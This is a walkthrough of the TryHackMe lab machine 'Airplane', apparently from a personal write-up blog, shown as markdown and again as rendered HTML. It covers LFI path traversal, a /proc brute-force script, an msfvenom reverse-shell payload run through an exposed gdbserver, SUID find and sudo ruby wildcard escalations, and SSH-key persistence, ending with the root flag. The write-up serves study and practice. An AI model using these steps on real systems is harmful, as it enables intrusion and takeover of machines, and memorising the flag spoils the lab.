---
title: "TryHackMe: Airplane"
date: "2026-12-26"
platform: ""
difficulty: "Medium"
category: ""
description: ""
editor_markdown: "Open ports:\n22 — SSH\n6048 — unidentified (later confirmed to be gdbserver )\n8000 — Werkzeug/Python web app\nService/version scan:\nnmap -T4 -n -sC -sV -Pn -p- 10.10.47.45\n\n![Screenshot 2026-12-26 180201.png](/Yassir-Dardar-Writeups/assets/images/cd1d4ed7-screenshot-2026-12-26-180201.png)\n\n![The app's \"About Airplanes\" page, served through the same page parameter — the first hint it's reading local files.](/Yassir-Dardar-Writeups/assets/images/a4f0786a-screenshot-2026-12-26-175542.png)\n\n![Found /airplane , which loads static content through ?page= — a classic Local File Inclusion (LFI) candidate.](/Yassir-Dardar-Writeups/assets/images/d9458677-screenshot-2026-12-26-180017.png)\n\n## LFI Exploitation\n\nConfirmed LFI by reading `/etc/passwd`:\n\n```\nhttp://airplane.thm:8000/airplane?page=../../../../../etc/passwd\n```\n\nThis revealed two non-system users: `hudson` and `carlos`.\n\nRead `/proc/self/environ` to confirm the web app runs as `hudson`, then pulled the app's source:\n\n```\nhttp://airplane.thm:8000/airplane?page=../../../../../home/hudson/app/app.py\n```\n\n```\n## Finding gdbserver\n\nBrute-forced `/proc/<pid>/cmdline` through the LFI to enumerate running processes:\n```\n\nimport requests\n\nfor i in range(1, 1001):\n    print(f\"\\r{i}\", end=\"\", flush=True)\n    url = f\"http://airplane.thm:8000/airplane?page=../../../../../proc/{i}/cmdline\"\n    response = requests.get(url)\n\nif response.status_code == 200:\n        content = response.text\n        if 'Page not found' not in content and content:\n            print(f\"\\r/proc/{i}/cmdline: {content}\")\n\n```\nThis revealed a process running:\n```\n\n/usr/bin/gdbserver 0.0.0.0:6048 airplane\n\n```\n## ## Foothold as hudson\n\nWith a live `gdbserver` listening on port `6048`, generated a reverse-shell ELF payload with `msfvenom`:\n```\n\nmsfvenom -p linux/x64/shell_reverse_tcp LHOST=<attacker_tun0_ip> LPORT=4444 PrependFork=true -f elf -o binary.elf\n\n```\nStarted a listener:\n```\n\nnc -lnvp 4444\n\nAttached to the remote `gdbserver` with GDB and uploaded/executed the payload:\n\n![Attaching GDB to the remote gdbserver on port 6048, uploading binary.elf, and setting it as the remote exec-file.](/Yassir-Dardar-Writeups/assets/images/d0c38b9f-screenshot-2026-12-26-180619.png)\n\ngdb\ntarget extended-remote airplane.thm:6048\nremote put binary.elf /home/hudson/binary.elf\nset remote exec-file /home/hudson/binary.elf\nrun\n\n```\nThis triggered a connect-back as `hudson` on the `nc` listener. Upgraded to a full TTY:\n```\n\npython3 -c 'import pty; pty.spawn(\"/bin/bash\")'\n\n# Ctrl+Z\n\nstty raw -echo; fg\nexport TERM=xterm\n\n## Privilege Escalation: hudson → carlos\n\n```\nEnumeration turned up a SUID binary owned by `carlos`:\n```\n\nfind / -perm -4000 -type f 2>/dev/null\n\n```\n`/usr/bin/find` had the SUID bit set. Per GTFOBins, abused it directly:\n```\n\nfind . -exec /bin/sh -p \\; -quit\nid\n\n```\nThis dropped into a shell with `euid=1000(carlos)`.\n```\n\n## Stabilizing access with an SSH key\n\nGenerated a fresh keypair on the attacking machine:\n\n![Screenshot 2026-12-26 181141.png](/Yassir-Dardar-Writeups/assets/images/caf16586-screenshot-2026-12-26-181141.png)\n\n```\nssh-keygen -t ed25519 -f id_ed25519 -N \"\"\ncat id_ed25519.pub\n```\n\n## From the find -spawned shell (as carlos), wrote the public key into carlos's own authorized_keys :\n\n```\nmkdir -p /home/carlos/.ssh\nchmod 700 /home/carlos/.ssh\necho '<id_ed25519.pub contents>' > /home/carlos/.ssh/authorized_keys\nchmod 600 /home/carlos/.ssh/authorized_keys\n```\n\n## Logged in cleanly over SSH:\n\n```\nchmod 600 id_ed25519\nssh -i id_ed25519 carlos@airplane.thm\n```\n\n## Privilege Escalation: carlos → root\n\nChecked sudo rights:\n\n```\nsudo -l\n```\n\nOutput showed:\n\n```\nUser carlos may run the following commands on airplane:\n(ALL) NOPASSWD: /usr/bin/ruby /root/*.rb\n```\n\nThe wildcard only restricts the script's name pattern, not its actual location — a classic wildcard/path-traversal sudo\nmisconfiguration. It can be defeated by writing a script outside /root and reaching it through ../ :\n\n```\necho 'exec \"/bin/sh\"' > /tmp/shell.rb\nsudo /usr/bin/ruby /root/../tmp/shell.rb\nid\n```\n\n![Screenshot 2026-12-26 181532.png](/Yassir-Dardar-Writeups/assets/images/cf6272dc-screenshot-2026-12-26-181532.png)\n\n## This drops into a root shell. Root flag:\n\n```\n190dcbeb688ce5fe029f26a1e5fce002\n```\n\n![Screenshot 2026-12-26 181653.png](/Yassir-Dardar-Writeups/assets/images/15478e95-screenshot-2026-12-26-181653.png)\n\n## Thanks for reading through this walkthrough! Have a great day :)"
---

<div class="rendered-markdown" markdown="0">
<p>Open ports:<br>22 — SSH<br>6048 — unidentified (later confirmed to be gdbserver )<br>8000 — Werkzeug/Python web app<br>Service/version scan:<br>nmap -T4 -n -sC -sV -Pn -p- 10.10.47.45</p>
<p><span class="article-figure"><img src="/Yassir-Dardar-Writeups/assets/images/cd1d4ed7-screenshot-2026-12-26-180201.png" alt="Screenshot 2026-12-26 180201.png"><span class="image-caption">Screenshot 2026-12-26 180201.png</span></span></p>
<p><span class="article-figure"><img src="/Yassir-Dardar-Writeups/assets/images/a4f0786a-screenshot-2026-12-26-175542.png" alt="The app&amp;#39;s &amp;quot;About Airplanes&amp;quot; page, served through the same page parameter — the first hint it&amp;#39;s reading local files."><span class="image-caption">The app&amp;#39;s &amp;quot;About Airplanes&amp;quot; page, served through the same page parameter — the first hint it&amp;#39;s reading local files.</span></span></p>
<p><span class="article-figure"><img src="/Yassir-Dardar-Writeups/assets/images/d9458677-screenshot-2026-12-26-180017.png" alt="Found /airplane , which loads static content through ?page= — a classic Local File Inclusion (LFI) candidate."><span class="image-caption">Found /airplane , which loads static content through ?page= — a classic Local File Inclusion (LFI) candidate.</span></span></p>
<h2>LFI Exploitation</h2>
<p>Confirmed LFI by reading <code>/etc/passwd</code>:</p>
<pre><code>http://airplane.thm:8000/airplane?page=../../../../../etc/passwd
</code></pre>
<p>This revealed two non-system users: <code>hudson</code> and <code>carlos</code>.</p>
<p>Read <code>/proc/self/environ</code> to confirm the web app runs as <code>hudson</code>, then pulled the app&#39;s source:</p>
<pre><code>http://airplane.thm:8000/airplane?page=../../../../../home/hudson/app/app.py
</code></pre>
<pre><code>## Finding gdbserver

Brute-forced `/proc/&lt;pid&gt;/cmdline` through the LFI to enumerate running processes:
</code></pre>
<p>import requests</p>
<p>for i in range(1, 1001):<br>    print(f&quot;\r&#123;i}&quot;, end=&quot;&quot;, flush=True)<br>    url = f&quot;<a href="http://airplane.thm:8000/airplane?page=../../../../../proc/%7Bi%7D/cmdline">http://airplane.thm:8000/airplane?page=../../../../../proc/&#123;i}/cmdline</a>&quot;<br>    response = requests.get(url)</p>
<p>if response.status_code == 200:<br>        content = response.text<br>        if &#39;Page not found&#39; not in content and content:<br>            print(f&quot;\r/proc/&#123;i}/cmdline: &#123;content}&quot;)</p>
<pre><code>This revealed a process running:
</code></pre>
<p>/usr/bin/gdbserver 0.0.0.0:6048 airplane</p>
<pre><code>## ## Foothold as hudson

With a live `gdbserver` listening on port `6048`, generated a reverse-shell ELF payload with `msfvenom`:
</code></pre>
<p>msfvenom -p linux/x64/shell_reverse_tcp LHOST=<attacker_tun0_ip> LPORT=4444 PrependFork=true -f elf -o binary.elf</p>
<pre><code>Started a listener:
</code></pre>
<p>nc -lnvp 4444</p>
<p>Attached to the remote <code>gdbserver</code> with GDB and uploaded/executed the payload:</p>
<p><span class="article-figure"><img src="/Yassir-Dardar-Writeups/assets/images/d0c38b9f-screenshot-2026-12-26-180619.png" alt="Attaching GDB to the remote gdbserver on port 6048, uploading binary.elf, and setting it as the remote exec-file."><span class="image-caption">Attaching GDB to the remote gdbserver on port 6048, uploading binary.elf, and setting it as the remote exec-file.</span></span></p>
<p>gdb<br>target extended-remote airplane.thm:6048<br>remote put binary.elf /home/hudson/binary.elf<br>set remote exec-file /home/hudson/binary.elf<br>run</p>
<pre><code>This triggered a connect-back as `hudson` on the `nc` listener. Upgraded to a full TTY:
</code></pre>
<p>python3 -c &#39;import pty; pty.spawn(&quot;/bin/bash&quot;)&#39;</p>
<h1>Ctrl+Z</h1>
<p>stty raw -echo; fg<br>export TERM=xterm</p>
<h2>Privilege Escalation: hudson → carlos</h2>
<pre><code>Enumeration turned up a SUID binary owned by `carlos`:
</code></pre>
<p>find / -perm -4000 -type f 2&gt;/dev/null</p>
<pre><code>`/usr/bin/find` had the SUID bit set. Per GTFOBins, abused it directly:
</code></pre>
<p>find . -exec /bin/sh -p ; -quit<br>id</p>
<pre><code>This dropped into a shell with `euid=1000(carlos)`.
</code></pre>
<h2>Stabilizing access with an SSH key</h2>
<p>Generated a fresh keypair on the attacking machine:</p>
<p><span class="article-figure"><img src="/Yassir-Dardar-Writeups/assets/images/caf16586-screenshot-2026-12-26-181141.png" alt="Screenshot 2026-12-26 181141.png"><span class="image-caption">Screenshot 2026-12-26 181141.png</span></span></p>
<pre><code>ssh-keygen -t ed25519 -f id_ed25519 -N &quot;&quot;
cat id_ed25519.pub
</code></pre>
<h2>From the find -spawned shell (as carlos), wrote the public key into carlos&#39;s own authorized_keys :</h2>
<pre><code>mkdir -p /home/carlos/.ssh
chmod 700 /home/carlos/.ssh
echo &#39;&lt;id_ed25519.pub contents&gt;&#39; &gt; /home/carlos/.ssh/authorized_keys
chmod 600 /home/carlos/.ssh/authorized_keys
</code></pre>
<h2>Logged in cleanly over SSH:</h2>
<pre><code>chmod 600 id_ed25519
ssh -i id_ed25519 carlos@airplane.thm
</code></pre>
<h2>Privilege Escalation: carlos → root</h2>
<p>Checked sudo rights:</p>
<pre><code>sudo -l
</code></pre>
<p>Output showed:</p>
<pre><code>User carlos may run the following commands on airplane:
(ALL) NOPASSWD: /usr/bin/ruby /root/*.rb
</code></pre>
<p>The wildcard only restricts the script&#39;s name pattern, not its actual location — a classic wildcard/path-traversal sudo<br>misconfiguration. It can be defeated by writing a script outside /root and reaching it through ../ :</p>
<pre><code>echo &#39;exec &quot;/bin/sh&quot;&#39; &gt; /tmp/shell.rb
sudo /usr/bin/ruby /root/../tmp/shell.rb
id
</code></pre>
<p><span class="article-figure"><img src="/Yassir-Dardar-Writeups/assets/images/cf6272dc-screenshot-2026-12-26-181532.png" alt="Screenshot 2026-12-26 181532.png"><span class="image-caption">Screenshot 2026-12-26 181532.png</span></span></p>
<h2>This drops into a root shell. Root flag:</h2>
<pre><code>190dcbeb688ce5fe029f26a1e5fce002
</code></pre>
<p><span class="article-figure"><img src="/Yassir-Dardar-Writeups/assets/images/15478e95-screenshot-2026-12-26-181653.png" alt="Screenshot 2026-12-26 181653.png"><span class="image-caption">Screenshot 2026-12-26 181653.png</span></span></p>
<h2>Thanks for reading through this walkthrough! Have a great day :)</h2>

</div>
